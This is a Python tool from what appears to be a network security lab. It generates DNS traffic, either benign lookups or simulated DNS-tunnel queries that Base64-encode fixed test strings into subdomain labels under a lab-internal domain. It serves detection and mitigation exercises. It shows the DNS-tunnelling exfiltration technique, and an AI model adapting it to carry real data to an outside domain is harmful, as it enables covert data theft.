"""Generador de consultas DNS para el Caso 2 (túnel) y tráfico benigno de fondo.

En modo ``tunnel`` envía consultas TXT cuyas etiquetas son Base64 de datos (como
en el PCAP del informe): subdominios largos y de alta entropía bajo un único
dominio base. En modo ``benign`` envía nombres de host cortos y comunes. Usa un
socket UDP real (el servidor responde), bajo el control de tasa del ``guard``.
"""
from __future__ import annotations

import argparse
import base64
import random
import socket
import sys
import time

from .. import guard
from ..net.packet import dns_query_message

BENIGN = ["www", "mail", "intranet", "dns1", "ntp", "web", "api", "cdn"]
BASE_DOMAIN = "exfil-test.lab.internal"
PAYLOADS = [b"this is test data chunk", b"hello world tunneling data",
            b"exfiltration payload block", b"command and control beacon"]


def generate(dst: str, mode: str, rate: float, count: int, base_domain: str = BASE_DOMAIN,
             txid_base: int | None = None) -> int:
    """Envía ``count`` consultas a ``rate``/s.

    ``txid_base``: si se da, el identificador DNS (``dns.id``) de la consulta ``i`` es
    ``txid_base + i``. Sirve de marcador de fase: en Wireshark, ``dns.id >= 0xf000``
    aísla la ráfaga posterior a la mitigación.
    """
    guard.check_destination(dst)
    guard.check_rate(rate)
    rng = random.Random(2)
    interval = 1.0 / rate
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", 0))
    # Espera corta a la respuesta: si el servidor descarta (mitigación), una espera larga
    # frenaría al propio generador y la tasa ofrecida dejaría de ser la configurada.
    sock.settimeout(0.05)
    sent = 0
    next_t = time.monotonic()
    for i in range(count):
        if mode == "tunnel":
            raw = PAYLOADS[i % len(PAYLOADS)] + bytes([i % 256])
            label = base64.b64encode(raw).decode().rstrip("=")
            qname = f"{label}.{base_domain}"
            qtype = "TXT"
        else:
            qname = f"{rng.choice(BENIGN)}.lab.internal"
            qtype = "A"
        # Los ids aleatorios usan 15 bits (< 0x8000): así el rango alto (>= 0xf000) queda
        # reservado a los marcadores de fase y ningún paquete ajeno cae dentro de él.
        txid = ((txid_base + i) & 0xFFFF) if txid_base is not None else rng.getrandbits(15)
        msg = dns_query_message(qname, qtype, txid=txid)
        try:
            sock.sendto(msg, (dst, 53))
            sent += 1
            try:
                sock.recvfrom(2048)  # drena la respuesta para no acumular ICMP
            except socket.timeout:
                pass
        except OSError:
            pass
        now = time.monotonic()
        next_t += interval
        if next_t > now:
            time.sleep(next_t - now)
    sock.close()
    return sent


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="netlab.tools.dns_gen")
    ap.add_argument("--dst", default="192.168.50.53")
    ap.add_argument("--mode", choices=["tunnel", "benign"], default="tunnel")
    ap.add_argument("--rate", type=float, default=7.0)
    ap.add_argument("--count", type=int, default=40)
    ap.add_argument("--txid-base", type=lambda x: int(x, 0), default=None,
                    help="dns.id inicial (marcador de fase), p. ej. 0xf000")
    args = ap.parse_args(argv)
    n = generate(args.dst, args.mode, args.rate, args.count, txid_base=args.txid_base)
    print(f"[dns_gen] {n} consultas DNS ({args.mode}) -> {args.dst}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
